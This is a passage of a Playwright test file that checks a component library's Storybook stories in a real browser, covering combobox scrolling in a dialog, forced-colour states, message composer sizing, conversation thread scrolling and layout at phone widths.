  await expect(page.getByText('Chosen: Agent 40')).toBeVisible();
  await expect.poll(() => page.evaluate(() => document.body.style.pointerEvents)).not.toBe('none');
  await page.getByRole('button', { name: 'Say hi' }).click();
  await expect(page.getByText('Said hi 1 times')).toBeVisible();
});

// Combobox is never modal (AXWM-3) either, so inside a modal Dialog its content brings its own scroll lock, or the
// dialog's lock swallows the wheel over the list. Picking closes the popover and the drawer: the page stays clickable.
test('components-combobox--inside-dialog: the list scrolls by wheel in the drawer, and the page is clickable after', async ({ page }) => {
  await page.setViewportSize(PHONE);
  await page.goto('/iframe.html?id=components-combobox--inside-dialog&viewMode=story');
  await page.getByRole('button', { name: 'Open navigation' }).click();
  const trigger = page.getByRole('combobox', { name: 'Agent' });
  await trigger.click();
  const list = page.getByRole('listbox', { name: 'Agent' });
  await list.waitFor();
  await expect(page.getByRole('combobox', { name: 'Search agents' })).toBeFocused();

  expect(await list.evaluate((el) => el.scrollTop)).toBe(0);
  const box = (await list.boundingBox())!;
  await page.mouse.move(box.x + box.width / 2, box.y + box.height / 2);
  await page.mouse.wheel(0, 400);
  await expect.poll(() => list.evaluate((el) => el.scrollTop)).toBeGreaterThan(0);

  // Escape closes only the popover, back to its trigger; the drawer stays.
  await page.keyboard.press('Escape');
  await expect(page.getByRole('listbox')).toHaveCount(0);
  await expect(trigger).toBeFocused();
  await expect(page.getByRole('dialog', { name: 'Navigation' })).toBeVisible();

  // Type to filter, pick with the keyboard: the popover and the drawer close, and the page must not be left frozen.
  await trigger.click();
  await page.keyboard.type('Agent 40');
  await page.keyboard.press('Enter');
  await expect(page.getByRole('listbox')).toHaveCount(0);
  await expect(page.getByText('Chosen: Agent 40')).toBeVisible();
  await expect(page.getByRole('dialog', { name: 'Navigation' })).toHaveCount(0);
  await expect.poll(() => page.evaluate(() => document.body.style.pointerEvents)).not.toBe('none');
  await page.getByRole('button', { name: 'Say hi' }).click();
  await expect(page.getByText('Said hi 1 times')).toBeVisible();
});

// Review Focus 4 at 390px: the open popover, its options and group headings end inside the screen, the long names wrap
// (each option grows taller rather than wider), and the page never scrolls sideways.
test('components-combobox--long-labels stays inside a 390px screen', async ({ page }) => {
  await page.setViewportSize(PHONE);
  await page.goto('/iframe.html?id=components-combobox--long-labels&viewMode=story');
  const dialog = page.getByRole('dialog', { name: 'Model' });
  await page.getByRole('listbox').waitFor();
  const right = PHONE.width + 0.5;
  for (const el of [dialog, ...(await dialog.locator('[role="option"], bdi').all())]) {
    const b = (await el.boundingBox())!;
    expect(b.x, await el.evaluate((n) => n.outerHTML.slice(0, 80))).toBeGreaterThanOrEqual(-0.5);
    expect(b.x + b.width, await el.evaluate((n) => n.outerHTML.slice(0, 80))).toBeLessThanOrEqual(right);
  }
  const long = page.getByRole('option', { name: /^An agent named x+/ });
  expect((await long.boundingBox())!.height).toBeGreaterThan(60);
  expect(await page.evaluate(() => document.documentElement.scrollWidth <= document.documentElement.clientWidth)).toBe(true);
  expect(await page.locator('img').count()).toBe(0);
});

// Forced colours (Windows High Contrast and similar): the browser repaints author fills as Canvas and author borders and
// outlines as CanvasText, so a state drawn only with a fill vanishes. Each control here must still show its state.
interface Paint {
  bg: string;
  borderColor: string;
  borderWidth: string;
  outline: string;
  thumbBg: string;
  thumbStart: string;
}
const paint = (el: Locator): Promise<Paint> =>
  el.evaluate((n) => {
    const s = getComputedStyle(n);
    const t = getComputedStyle(n, '::before');
    // A painted outline: a style, a width, and a colour that isn't fully transparent.
    const visible = s.outlineStyle !== 'none' && s.outlineWidth !== '0px' && !/rgba\(.*,\s*0\)$/.test(s.outlineColor);
    return {
      bg: s.backgroundColor,
      borderColor: s.borderTopColor,
      borderWidth: s.borderTopWidth,
      outline: visible ? `${s.outlineStyle} ${s.outlineWidth} ${s.outlineColor}` : 'none',
      thumbBg: t.backgroundColor,
      thumbStart: t.insetInlineStart,
    };
  });

// Text working: what the treatment paints. `fill` is the glyphs' own paint (-webkit-text-fill-color), apart from
// `color`. Transparent, it lets the gradient clipped to the text show through, so the moving band draws the words.
interface Working {
  animationName: string;
  fill: string;
  color: string;
  backgroundImage: string;
  backgroundClip: string;
  webkitBackgroundClip: string;
  /** The story still asks for the treatment: without this, the plain-text tests would pass on a story that dropped it. */
  treated: boolean;
}
const working = async (page: Page): Promise<Working> => {
  await page.goto('/iframe.html?id=components-text--working&viewMode=story');
  const words = page.getByText('Thinking…');
  await words.waitFor();
  return words.evaluate((n) => {
    const s = getComputedStyle(n);
    return {
      animationName: s.animationName,
      fill: s.getPropertyValue('-webkit-text-fill-color'),
      color: s.color,
      backgroundImage: s.backgroundImage,
      backgroundClip: s.backgroundClip,
      webkitBackgroundClip: s.getPropertyValue('-webkit-background-clip'),
      treated: n.classList.contains('motion-safe:ax-text-working'),
    };
  });
};
const TRANSPARENT = 'rgba(0, 0, 0, 0)';

// S5b-3: full-screen pages. A phone-height page taller than the screen starts at the top and scrolls to its last
// control; a name with no spaces wraps instead of widening the page; the shared page's body fills the window.
test('components-focuspage--step-phone starts at the top and scrolls to its last control', async ({ page }) => {
  await page.setViewportSize({ width: 390, height: 600 });
  await page.goto('/iframe.html?id=components-focuspage--step-phone&viewMode=story');
  const h1 = page.getByRole('heading', { level: 1 });
  await h1.waitFor();
  const docHeight = await page.evaluate(() => document.documentElement.scrollHeight);
  expect(docHeight).toBeGreaterThan(600);
  const top = await h1.boundingBox();
  expect(top!.y).toBeGreaterThanOrEqual(0);
  const last = page.getByRole('button').last();
  await last.scrollIntoViewIfNeeded();
  const box = await last.boundingBox();
  expect(box!.y + box!.height).toBeLessThanOrEqual(600);
  expect(await page.evaluate(() => document.documentElement.scrollWidth)).toBeLessThanOrEqual(390);
});

test('components-focuspage--long-unbroken-name-phone stays inside its 390px box', async ({ page }) => {
  await page.setViewportSize({ width: 390, height: 600 });
  await page.goto('/iframe.html?id=components-focuspage--long-unbroken-name-phone&viewMode=story');
  const h1 = page.getByRole('heading', { level: 1 });
  await h1.waitFor();
  expect(await page.evaluate(() => document.documentElement.scrollWidth)).toBeLessThanOrEqual(390);
  const box = await h1.boundingBox();
  expect(box!.x + box!.width).toBeLessThanOrEqual(390);
});

test('components-basepage--long-unbroken-title-phone stays inside its 390px box', async ({ page }) => {
  await page.setViewportSize({ width: 390, height: 600 });
  await page.goto('/iframe.html?id=components-basepage--long-unbroken-title-phone&viewMode=story');
  const h1 = page.getByRole('heading', { level: 1 });
  await h1.waitFor();
  expect(await page.evaluate(() => document.documentElement.scrollWidth)).toBeLessThanOrEqual(390);
  const box = await h1.boundingBox();
  expect(box!.x + box!.width).toBeLessThanOrEqual(390);
});

test('components-basepage--shared-page: the body fills the screen', async ({ page }) => {
  await page.setViewportSize({ width: 800, height: 1000 });
  await page.goto('/iframe.html?id=components-basepage--shared-page&viewMode=story');
  const body = page.locator('main header + *');
  await body.waitFor();
  const box = await body.boundingBox();
  expect(box!.y + box!.height).toBeGreaterThanOrEqual(1000 - 33);
  expect(box!.y + box!.height).toBeLessThanOrEqual(1000);
});

test.describe('forced colors', () => {
  test.beforeEach(async ({ page }) => page.emulateMedia({ forcedColors: 'active' }));

  // Forced colours drop a gradient background, and nothing promises to force the glyph fill, so the treatment is off:
  // the system text colour draws the words.
  test('components-text--working: forced colours show plain text', async ({ page }) => {
    const s = await working(page);
    expect(s.treated).toBe(true);
    expect(s.fill).not.toBe(TRANSPARENT);
    expect(s.backgroundImage).toBe('none');
  });

  // The current row has an outline in the text colour here. Focus on it puts one ring in the highlight colour in that
  // outline's place, round the whole row, and none round the words.
  test('focus on the current NavItem is one ring, in place of the mark for current', async ({ page }) => {
    await page.goto('/iframe.html?id=components-nav--in-sidebar&viewMode=story');
    const today = page.getByRole('button', { name: 'Today 2 waiting on you' });
    const rings = () => today.evaluate((button) => {
      const ring = (el: Element, pseudo?: string) => {
        const s = getComputedStyle(el, pseudo);
        return s.outlineStyle === 'none' || s.outlineWidth === '0px' ? 'none' : `${s.outlineWidth} ${s.outlineColor} ${s.outlineOffset}`;
      };
      const probe = document.body.appendChild(document.createElement('i'));
      probe.style.cssText = 'forced-color-adjust: none; color: Highlight';
      const highlight = getComputedStyle(probe).color;
      probe.style.color = 'CanvasText';
      const text = getComputedStyle(probe).color;
      probe.remove();
      return { highlight, text, row: ring(button.closest('li')!), layer: ring(button, '::after'), words: ring(button) };
    });
    await page.getByRole('button', { name: 'Tasks', exact: true }).focus();
    const { highlight, text, ...current } = await rings();
    expect(highlight).not.toBe(text);
    expect(current).toEqual({ row: 'none', layer: `2px ${text} -2px`, words: 'none' });
    await page.keyboard.press('Shift+Tab');
    await expect(today).toBeFocused();
    expect(await rings()).toMatchObject({ row: 'none', layer: `2px ${highlight} -2px`, words: 'none' });
  });

  test('a Switch keeps an outlined track and a visible thumb, and on and off differ', async ({ page }) => {
    const read = async (story: string) => {
      await page.goto(`/iframe.html?id=components-switch--${story}&viewMode=story`);
      const sw = page.getByRole('switch');
      await sw.waitFor();
      return { p: await paint(sw), shot: await sw.screenshot() };
    };
    const off = await read('default');
    const on = await read('checked');
    for (const { p } of [off, on]) {
      expect(p.borderWidth).toBe('2px');
      expect(p.borderColor).not.toBe(p.bg);
      expect(p.thumbBg).not.toBe(p.bg);
    }
    expect(on.p.bg).not.toBe(off.p.bg);
    expect(on.p.thumbStart).not.toBe(off.p.thumbStart);
    expect(on.shot.equals(off.shot)).toBe(false);
  });

  test('a segmented RadioGroup marks the checked option by more than colour', async ({ page }) => {
    await page.goto('/iframe.html?id=components-radiogroup--segmented&viewMode=story');
    const segment = (name: string) => page.getByRole('radio', { name }).locator('xpath=following-sibling::span[1]');
    await page.getByRole('radio', { name: 'Every hour' }).waitFor();
    await expect(page.getByRole('radio', { name: 'Every hour' })).toBeChecked();
    const chosen = await paint(segment('Every hour'));
    const other = await paint(segment('Every day'));
    expect(chosen.borderColor).not.toBe(other.borderColor);
    expect(parseFloat(chosen.borderWidth)).toBeGreaterThan(parseFloat(other.borderWidth));
  });
});

// Arrow keys move the pick between a segmented group's options: the browser's own radio group does it, which jsdom
// can't model. Two options with the first checked, as Today's Needs you / Working filter is.
test('components-radiogroup--segmented-no-icons: arrow keys move the pick between the options', async ({ page }) => {
  await page.goto('/iframe.html?id=components-radiogroup--segmented-no-icons&viewMode=story');
  const keep = page.getByRole('radio', { name: 'Keep' });
  const fresh = page.getByRole('radio', { name: 'Start fresh' });
  await keep.waitFor();
  await expect(keep).toBeChecked();
  await keep.focus();
  await page.keyboard.press('ArrowRight');
  await expect(fresh).toBeChecked();
  await expect(fresh).toBeFocused();
  await expect(keep).not.toBeChecked();
  await page.keyboard.press('ArrowLeft');
  await expect(keep).toBeChecked();
  await expect(keep).toBeFocused();
});

// PageHeader's status keeps its whole word beside a long title: the title wraps instead (jsdom can't measure). Before,
// the status shrank with the title and its badge cut the word to "N…". A phone is compact, so 390px uses that story.
// The unbroken stories' title is one long link with no spaces: it breaks inside the token, so nothing scrolls sideways.
for (const [story, viewport] of [
  ['long-title-and-status-phone', { width: 390, height: 844 }],
  ['long-title-and-status', { width: 1440, height: 900 }],
  ['long-unbroken-title-and-status-phone', { width: 390, height: 844 }],
  ['long-unbroken-title-and-status', { width: 1440, height: 900 }],
] as const) {
  test(`components-detailpage--${story}: the status is never clipped at ${viewport.width}px`, async ({ page }) => {
    await page.setViewportSize(viewport);
    await page.goto(`/iframe.html?id=components-detailpage--${story}&viewMode=story`);
    const title = page.getByRole('heading', { level: 1 });
    await title.waitFor();
    await page.evaluate(() => document.fonts.ready);
    const word = page.locator('header span[title="Needs you"]');
    await expect(word).toHaveText('Needs you');
    const fits = await word.evaluate((n) => ({ scroll: n.scrollWidth, client: n.clientWidth }));
    expect(fits.client, 'the status word is not cut').toBeGreaterThanOrEqual(fits.scroll);
    expect(fits.client).toBeGreaterThan(0);
    // The whole badge is on screen, and the title really wrapped to make room (it's long at both widths).
    const badge = (await word.locator('xpath=..').boundingBox())!;
    expect(badge.x).toBeGreaterThanOrEqual(0);
    expect(badge.x + badge.width).toBeLessThanOrEqual(viewport.width);
    const lineHeight = await title.evaluate((n) => parseFloat(getComputedStyle(n).lineHeight));
    expect((await title.boundingBox())!.height).toBeGreaterThan(lineHeight * 1.5);
    // Nothing scrolls sideways: not the document, and not the page's scroller (a clipping main would hide the overflow
    // from the document, so the scroller is checked too). The badge sits inside the scroller's box.
    const sideways = await title.evaluate((h1) => {
      let scroller: HTMLElement | null = h1.parentElement;
      while (scroller && getComputedStyle(scroller).overflowY !== 'auto') scroller = scroller.parentElement;
      const doc = document.documentElement;
      const box = scroller!.getBoundingClientRect();
      return {
        doc: { scroll: doc.scrollWidth, client: doc.clientWidth },
        scroller: { scroll: scroller!.scrollWidth, client: scroller!.clientWidth, left: box.left, right: box.right },
      };
    });
    expect(sideways.doc.scroll, 'the document does not scroll sideways').toBeLessThanOrEqual(sideways.doc.client);
    expect(sideways.scroller.scroll, 'the page does not scroll sideways').toBeLessThanOrEqual(sideways.scroller.client);
    expect(badge.x).toBeGreaterThanOrEqual(sideways.scroller.left);
    expect(badge.x + badge.width).toBeLessThanOrEqual(sideways.scroller.right);
  });
}

// The highlighted item in an overlay is the keyboard's place. Its fill is close to the overlay's own colour and is
// repainted away under forced colours, so it also carries an inset ring; no other item does.
for (const forcedColors of ['none', 'active'] as const) {
  test(`the highlighted Menu item and Combobox option carry a ring (forced colours ${forcedColors})`, async ({ page }) => {
    await page.emulateMedia({ forcedColors, colorScheme: 'dark' });
    await page.goto('/iframe.html?id=components-menu--open&globals=theme:dark&viewMode=story');
    await page.getByRole('menu').waitFor();
    await page.keyboard.press('ArrowDown');
    const first = page.getByRole('menuitem', { name: /^Juniper/ });
    await expect(first).toBeFocused();
    expect((await paint(first)).outline).not.toBe('none');
    expect((await paint(page.getByRole('menuitem', { name: /^Fern/ }))).outline).toBe('none');

    await page.goto('/iframe.html?id=components-combobox--open-with-groups&globals=theme:dark&viewMode=story');
    await page.getByRole('listbox').waitFor();
    const highlighted = page.locator('[role="option"][aria-selected="true"]');
    await expect(highlighted).toHaveCount(1);
    expect((await paint(highlighted)).outline).not.toBe('none');
    expect((await paint(page.locator('[role="option"][aria-selected="false"]').first())).outline).toBe('none');
  });
}

// Composer grows with its text in a real browser (jsdom can't measure): one line to start, taller with each Shift+Enter
// line, capped at 320px (or 40% of the viewport), then it scrolls. Enter sends (the story clears the text) and the box
// shrinks back. Nothing is measured into a style attribute.
test('components-composer--default grows with its lines, caps, scrolls, and shrinks after a send', async ({ page }) => {
  await page.setViewportSize({ width: 800, height: 1000 });
  await page.goto('/iframe.html?id=components-composer--default&viewMode=story');
  const box = page.getByRole('textbox', { name: 'Message Quill' });
  await box.waitFor();
  const height = async () => (await box.boundingBox())!.height;
  const one = await height();
  await box.click();
  await page.keyboard.type('first');
  await page.keyboard.press('Shift+Enter');
  // Straight after Shift+Enter the new line is empty (a trailing newline): it already counts.
  expect(await box.inputValue()).toBe('first\n');
  expect(await height()).toBeGreaterThan(one);
  await page.keyboard.type('second');
  expect(await box.inputValue()).toBe('first\nsecond');
  const two = await height();
  expect(two).toBeGreaterThan(one);
  for (let i = 0; i < 30; i++) {
    await page.keyboard.press('Shift+Enter');
    await page.keyboard.type(`line ${i}`);
  }
  const capped = await height();
  expect(capped).toBeLessThanOrEqual(320.5);
  expect(await box.evaluate((n) => n.scrollHeight > n.clientHeight)).toBe(true);
  expect(await box.getAttribute('style')).toBeNull();
  await page.keyboard.press('Enter');
  await expect(box).toHaveValue('');
  expect(await height()).toBeLessThanOrEqual(one + 0.5);
  // A long line with no breaks grows it too: that is field-sizing (rows only counts typed lines).
  await page.keyboard.type('word '.repeat(80));
  expect(await box.inputValue()).not.toContain('\n');
  expect(await height()).toBeGreaterThan(one);
});

// The message box in a real browser. What sits before the text shares its line while the text keeps 173px; with less, the
// text takes the next line. Send is beside the text on either, and nothing is wider than the box. (In a box under about
// 231px, narrower than on any phone, Send does drop to a line of its own.)
interface Box {
  x: number;
  y: number;
  width: number;
  height: number;
}
const messageBox = async (page: Page, name: string): Promise<{ group: Box; text: Box; send: Box; tools: Box[] }> => {
  const group = page.getByRole('group', { name });
  const buttons = await group.getByRole('button').all();
  const tools = await Promise.all(buttons.slice(0, -1).map(async (b) => (await b.boundingBox())!));
  return {
    group: (await group.boundingBox())!,
    text: (await group.getByRole('textbox').boundingBox())!,
    send: (await group.getByRole('button', { name: 'Send' }).boundingBox())!,
    tools,
  };
};
const end = (b: Box): number => b.x + b.width;
const foot = (b: Box): number => b.y + b.height;

test('components-composer--long-agent-name at 320px: the text keeps its room and nothing sticks out', async ({ page }) => {
  await page.setViewportSize({ width: 320, height: 600 });
  await page.goto('/iframe.html?id=components-composer--long-agent-name&viewMode=story');
  await page.getByRole('group', { name: 'Message an agent' }).waitFor();
  await page.evaluate(() => document.fonts.ready);
  const { group, text, send, tools } = await messageBox(page, 'Message an agent');
  expect(text.width).toBeGreaterThanOrEqual(173);
  expect(await page.evaluate(() => document.documentElement.scrollWidth <= window.innerWidth)).toBe(true);
  for (const b of [text, send, ...tools]) {
    expect(b.x).toBeGreaterThanOrEqual(group.x);
    expect(end(b)).toBeLessThanOrEqual(end(group));
  }
  // The picker and the plus share the first line, the plus whole; the text and Send share the second.
  const [plus, picker] = tools as [Box, Box];
  expect(plus.width).toBe(44);
  expect(picker.y).toBe(plus.y);
  expect(text.y).toBeGreaterThanOrEqual(foot(picker));
  expect(foot(send)).toBe(foot(text));
  expect(send.x).toBeGreaterThanOrEqual(end(text));
  // The name is cut, the arrow after it isn't, and a screen reader still gets the whole name.
  const button = page.getByRole('button', { name: 'Customer onboarding and renewals assistant' });
  const words = button.getByText('Customer onboarding and renewals assistant');
  expect(await words.evaluate((n) => n.scrollWidth > n.clientWidth && getComputedStyle(n).textOverflow)).toBe('ellipsis');
  const arrow = (await button.locator('svg').boundingBox())!;
  expect(arrow.width).toBe(11);
  expect(end(arrow)).toBeLessThanOrEqual(end(picker));
  // An empty box is one line, however long its hint is.
  expect(text.height).toBe(44);
});

test('components-composer--with-attach-and-tools: Send is beside the text at every width', async ({ page }) => {
  await page.goto('/iframe.html?id=components-composer--with-attach-and-tools&viewMode=story');
  await page.getByRole('group', { name: 'Message an agent' }).waitFor();
  await page.evaluate(() => document.fonts.ready);
  let oneLine = 0;
  let twoLines = 0;
  // From the narrowest phone there is. Under 264px the text's room and Send no longer fit on one line.
  for (let width = 280; width <= 480; width += 4) {
    await page.setViewportSize({ width, height: 600 });
    const { group, text, send, tools } = await messageBox(page, 'Message an agent');
    expect(text.width, `${width}px`).toBeGreaterThanOrEqual(173);
    expect(foot(send), `${width}px`).toBe(foot(text));
    expect(send.x - end(text), `${width}px`).toBeCloseTo(4, 1);
    // Send ends at the box's own padding and outline, so the text has all the room there is.
    expect(end(group) - end(send), `${width}px`).toBeCloseTo(5, 1);
    if (foot(tools[0]!) === foot(text)) oneLine += 1;
    else twoLines += 1;
  }
  // The sweep passed over the width where the text moves down.
  expect(oneLine).toBeGreaterThan(5);
  expect(twoLines).toBeGreaterThan(5);
});

// At 390px the buttons before the text have a line of their own, 4px over it: they stay there, and Send stays with the text.
for (const { width, control, over } of [
  { width: 800, control: 30, over: 0 },
  { width: 390, control: 44, over: 48 },
]) {
  test(`components-composer--with-attach-and-tools at ${width}px: one line of text is as tall as the buttons, which keep their place as it grows`, async ({ page }) => {
    await page.setViewportSize({ width, height: 600 });
    await page.goto('/iframe.html?id=components-composer--with-attach-and-tools&viewMode=story');
    await page.getByRole('group', { name: 'Message an agent' }).waitFor();
    const { group, text, send } = await messageBox(page, 'Message an agent');
    expect(text.height).toBe(control);
    expect(send.height).toBe(control);
    // The box is that line, the one over it if there is one, and its own padding and outline.
    expect(group.height).toBe(over + control + 10);
    await page.getByRole('textbox', { name: 'Message an agent' }).click();
    for (const line of ['one', 'two', 'three']) {
      await page.keyboard.type(line);
      await page.keyboard.press('Shift+Enter');
    }
    const grown = await messageBox(page, 'Message an agent');
    expect(grown.text.height).toBe(control + 60);
    expect(Math.abs(foot(grown.send) - foot(grown.text))).toBeLessThanOrEqual(1);
    const place = over === 0 ? foot(grown.text) : grown.text.y - 4;
    for (const b of grown.tools) expect(Math.abs(foot(b) - place)).toBeLessThanOrEqual(1);
  });
}

// At phone width the composer, its buttons and a long unbroken line all stay inside the 390px viewport, and the
// textarea caps lower (200px or a quarter of the viewport, here 175px) so the keyboard and the thread keep their room.
test('components-composer--phone stays inside a 390px viewport', async ({ page }) => {
  await page.setViewportSize({ width: 390, height: 700 });
  await page.goto('/iframe.html?id=components-composer--phone&viewMode=story');
  const group = page.getByRole('group', { name: 'Message Quill' });
  await group.waitFor();
  const right = 390.5;
  for (const el of [group, page.getByRole('button', { name: 'Send' }), page.getByRole('button', { name: 'Attach a file' })]) {
    const b = (await el.boundingBox())!;
    expect(b.x + b.width).toBeLessThanOrEqual(right);
  }
  expect(await page.evaluate(() => document.documentElement.scrollWidth <= window.innerWidth)).toBe(true);
  const box = page.getByRole('textbox', { name: 'Message Quill' });
  await box.click();
  await page.keyboard.press('End');
  for (let i = 0; i < 20; i++) {
    await page.keyboard.press('Shift+Enter');
    await page.keyboard.type(`line ${i}`);
  }
  expect((await box.boundingBox())!.height).toBeLessThanOrEqual(175.5);
  expect(await box.evaluate((n) => n.scrollHeight > n.clientHeight)).toBe(true);
});

// Thread in a real browser (Review Focus 4). thread.test.tsx stubs the scroller's three numbers in jsdom; here the layout,
// the wheel, the keyboard and growth after layout (a chart decoding) are real.
interface Scroll {
  top: number;
  height: number;
  client: number;
}
const conversation = (page: Page): Locator => page.getByRole('region', { name: 'Conversation with Quill' });
const scrollOf = (el: Locator): Promise<Scroll> =>
  el.evaluate((n) => ({ top: n.scrollTop, height: n.scrollHeight, client: n.clientHeight }));
const atEnd = (s: Scroll): boolean => s.top + s.client >= s.height - 1;
// A wheel or key scroll animates: wait until the position holds for two samples, then report it.
async function settle(el: Locator): Promise<Scroll> {
  let last = await scrollOf(el);
  for (let i = 0; i < 40; i++) {
    await el.page().waitForTimeout(60);
    const now = await scrollOf(el);
    if (now.top === last.top) return now;
    last = now;
  }
  return last;
}

test('components-thread--long-thread opens at its newest line, and keeps it once the chart at the end has decoded', async ({ page }) => {
  await page.goto('/iframe.html?id=components-thread--long-thread&viewMode=story');
  const thread = conversation(page);
  await thread.waitFor();
  const chart = thread.getByRole('img', { name: /^Visitors per minute/ });
  // The chart has no height until it decodes, which lands between the thread's first pin and the frame that reports
  // that pin's scroll: the event then measures the reader as scrolled up. The thread must still end at the chart.
  await expect.poll(() => chart.evaluate((img) => (img as HTMLImageElement).complete && (img as HTMLImageElement).naturalHeight > 0)).toBe(true);
  await page.evaluate(() => document.fonts.ready);
  await expect.poll(async () => atEnd(await scrollOf(thread))).toBe(true);
  const s = await scrollOf(thread);
  expect(s.height).toBeGreaterThan(s.client * 2);
  const region = (await thread.boundingBox())!;
  const picture = (await chart.boundingBox())!;
  expect(picture.height).toBeGreaterThan(100);
  expect(picture.y + picture.height).toBeLessThanOrEqual(region.y + region.height + 1);
});

// Each turn says who is speaking in hidden words. They are positioned, so without a positioned turn around them they would
// escape the thread's scroller, and the page would scroll as far as the conversation is long.
test('components-thread--long-thread: only the thread scrolls, never the page', async ({ page }) => {
  await page.goto('/iframe.html?id=components-thread--long-thread&viewMode=story');
  const thread = conversation(page);
  await thread.waitFor();
  await page.evaluate(() => document.fonts.ready);
  await expect(thread.getByText('You said:').first()).toBeAttached();
  const s = await scrollOf(thread);
  expect(s.height).toBeGreaterThan(s.client);
  expect(await page.evaluate(() => document.documentElement.scrollHeight - window.innerHeight)).toBeLessThanOrEqual(0);
});

test('components-thread--streaming follows a streaming reply, stays put while the reader reads back, and follows again from the end', async ({ page }) => {
  await page.goto('/iframe.html?id=components-thread--streaming&viewMode=story');
  const thread = conversation(page);
  await thread.waitFor();
  await page.evaluate(() => document.fonts.ready);
  await expect.poll(async () => atEnd(await scrollOf(thread))).toBe(true);
  const grownPast = async (height: number) =>
    expect.poll(async () => (await scrollOf(thread)).height, { timeout: 5_000 }).toBeGreaterThan(height);

  await page.getByRole('button', { name: 'Stream a reply' }).click();
  // At the end, it follows each chunk: the pin lands in the same commit as the chunk, so no sample sees it behind.
  for (let i = 0; i < 2; i++) {
    const before = await scrollOf(thread);
    await grownPast(before.height);
    expect(atEnd(await scrollOf(thread))).toBe(true);
  }

  // The reader scrolls up with the wheel while the reply streams.
  const box = (await thread.boundingBox())!;
  await page.mouse.move(box.x + box.width / 2, box.y + box.height / 2);
  await page.mouse.wheel(0, -600);
  const reading = await settle(thread);
  expect(atEnd(reading)).toBe(false);
  // Chunks keep landing underneath, and the reader isn't moved.
  await grownPast(reading.height + 20);
  expect((await scrollOf(thread)).top).toBe(reading.top);

  // Back down to the end: it follows again, to the reply's last line.
  await page.mouse.wheel(0, 10_000);
  const back = await settle(thread);
  expect(atEnd(back)).toBe(true);
  await grownPast(back.height);
  expect(atEnd(await scrollOf(thread))).toBe(true);
  await expect(page.getByRole('button', { name: 'Reply finished' })).toBeVisible({ timeout: 10_000 });
  expect(atEnd(await scrollOf(thread))).toBe(true);
  await expect(thread.getByText('That’s everything for tonight.')).toBeInViewport();
});

test('components-thread--with-footer: the footer stays under the thread, sends follow, and the keyboard and late growth defer to the reader', async ({ page }) => {
  await page.goto('/iframe.html?id=components-thread--with-footer&viewMode=story');
  const thread = conversation(page);
  await thread.waitFor();
  await page.evaluate(() => document.fonts.ready);
  await expect.poll(async () => atEnd(await scrollOf(thread))).toBe(true);
  const group = page.getByRole('group', { name: 'Message Quill' });
  const field = page.getByRole('textbox', { name: 'Message Quill' });
  // Under the region, not in it, and whole on screen while the thread is many screens long.
  const r = (await thread.boundingBox())!;
  const g = (await group.boundingBox())!;
  expect(g.y).toBeGreaterThanOrEqual(r.y + r.height - 0.5);
  expect(g.y + g.height).toBeLessThanOrEqual(600);
  expect(await thread.evaluate((n) => n.contains(document.querySelector('textarea')))).toBe(false);
  const send = async (text: string) => {
    await field.focus();
    await page.keyboard.type(text);
    await page.keyboard.press('Enter');
    await expect(thread.getByText(text, { exact: true })).toBeAttached();
  };

  // At the end, a send lands in view.
  await send('Ship it');
  expect(atEnd(await scrollOf(thread))).toBe(true);
  await expect(thread.getByText('Ship it', { exact: true })).toBeInViewport();

  // Focused (it is focusable by code; a click on it does the same), the region scrolls by keyboard. Home: the top. A
  // send now leaves the reader where they are.
  await thread.focus();
  await page.keyboard.press('Home');
  expect((await settle(thread)).top).toBe(0);
  await send('One more');
  expect((await scrollOf(thread)).top).toBe(0);
  // End: the newest line again, and the next send follows.
  await thread.focus();
  await page.keyboard.press('End');
  expect(atEnd(await settle(thread))).toBe(true);
  await send('Last one');
  expect(atEnd(await scrollOf(thread))).toBe(true);

  // Growth no render announces (a picture decoding, a frame reporting its height), made here outside React: followed
  // at the end...
  const growLastRow = () =>
    thread.evaluate((n) => {
      const late = document.createElement('div');
      late.style.height = '300px';
      n.firstElementChild!.lastElementChild!.append(late);
    });
  await growLastRow();
  await expect.poll(async () => atEnd(await scrollOf(thread))).toBe(true);
  // ...and not after the reader has scrolled up.
  await thread.focus();
  await page.keyboard.press('Home');
  expect((await settle(thread)).top).toBe(0);
  await growLastRow();
  await page.waitForTimeout(300);
  expect((await scrollOf(thread)).top).toBe(0);
});

test('components-thread--centered centres the welcome and the composer together', async ({ page }) => {
  await page.goto('/iframe.html?id=components-thread--centered&viewMode=story');
  const thread = conversation(page);
  await thread.waitFor();
  await page.evaluate(() => document.fonts.ready);
  const root = thread.locator('xpath=..');
  const footer = thread.locator('xpath=following-sibling::div[1]');
  const box = (await root.boundingBox())!;
  const top = (await thread.boundingBox())!.y - box.y;
  const f = (await footer.boundingBox())!;
  const bottom = box.y + box.height - (f.y + f.height);
  expect(await footer.getByRole('group', { name: 'Message Quill' }).count()).toBe(1);
  expect(top).toBeGreaterThan(8);
  expect(Math.abs(top - bottom)).toBeLessThanOrEqual(1);
  expect(await root.evaluate((n) => n.scrollHeight <= n.clientHeight)).toBe(true);
});

test('components-thread--centered-phone: a welcome taller than its pane starts at the top, and the composer scrolls into view', async ({ page }) => {
  await page.setViewportSize({ width: 390, height: 600 });
  await page.goto('/iframe.html?id=components-thread--centered-phone&viewMode=story');
  const thread = conversation(page);
  await thread.waitFor();
  await page.evaluate(() => document.fonts.ready);
  const root = thread.locator('xpath=..');
  // Taller than its pane: the whole column scrolls, and it opens at the top.
  expect(await root.evaluate((n) => n.scrollHeight > n.clientHeight + 40 && n.scrollTop === 0)).toBe(true);
  // "Safe" centring: nothing starts above the scroll origin, where no scrolling could reach it.
  const pane = (await root.boundingBox())!;
  expect((await thread.boundingBox())!.y).toBeGreaterThanOrEqual(pane.y - 0.5);
  expect((await page.getByText('Nothing here yet', { exact: true }).boundingBox())!.y).toBeGreaterThanOrEqual(pane.y);
  // The composer can be scrolled whole into view, and nothing scrolls sideways.
  const group = page.getByRole('group', { name: 'Message Quill' });
  await group.scrollIntoViewIfNeeded();
  const g = (await group.boundingBox())!;
  const after = (await root.boundingBox())!;
  expect(g.y).toBeGreaterThanOrEqual(after.y - 0.5);
  expect(g.y + g.height).toBeLessThanOrEqual(after.y + after.height + 0.5);
  expect(await page.evaluate(() => document.documentElement.scrollWidth <= window.innerWidth)).toBe(true);
});

// Real layout at 390px: a person's long unbroken run wraps inside the bubble (every character on screen), the bubble
// keeps to 80% of the column at its end, and nothing scrolls sideways. jsdom can only see the classes.
test('components-message--long-word-phone wraps a long run inside the bubble at 390px', async ({ page }) => {
  await page.setViewportSize({ width: 390, height: 600 });
  await page.goto('/iframe.html?id=components-message--long-word-phone&viewMode=story');
  const bubble = page.locator('#storybook-root [dir="auto"]').first();
  await bubble.waitFor();
